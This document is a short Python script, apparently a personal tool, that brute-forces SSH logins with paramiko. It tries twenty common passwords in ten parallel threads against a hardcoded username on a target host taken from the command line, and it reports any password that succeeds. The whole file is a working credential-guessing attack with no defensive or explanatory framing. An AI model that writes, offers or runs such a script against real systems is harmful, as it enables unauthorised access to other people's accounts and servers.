import paramiko, sys, logging
from concurrent.futures import ThreadPoolExecutor
logging.getLogger("paramiko").setLevel(logging.CRITICAL)

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
user = "anas"
passwords = ["1234","admin","root","password","toor","azerty","qwerty","000000",
             "test","hello","letmein","welcome","iloveyou","dragon","monkey",
             "sunshine","princess","football","123456","abc123"]

def attempt(pw):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(target, 22, user, pw, timeout=5, auth_timeout=5,
                  banner_timeout=5, allow_agent=False, look_for_keys=False)
        print(f"[+] SUCCESS: {pw}")
    except paramiko.AuthenticationException:
        print(f"[-] failed: {pw}")
    except Exception:
        print(f"[!] {pw}: connection error")
    finally:
        c.close()

print(f"Brute forcing SSH on {target} as '{user}' (parallel)...")
with ThreadPoolExecutor(max_workers=10) as pool:
    pool.map(attempt, passwords)
print("Done.")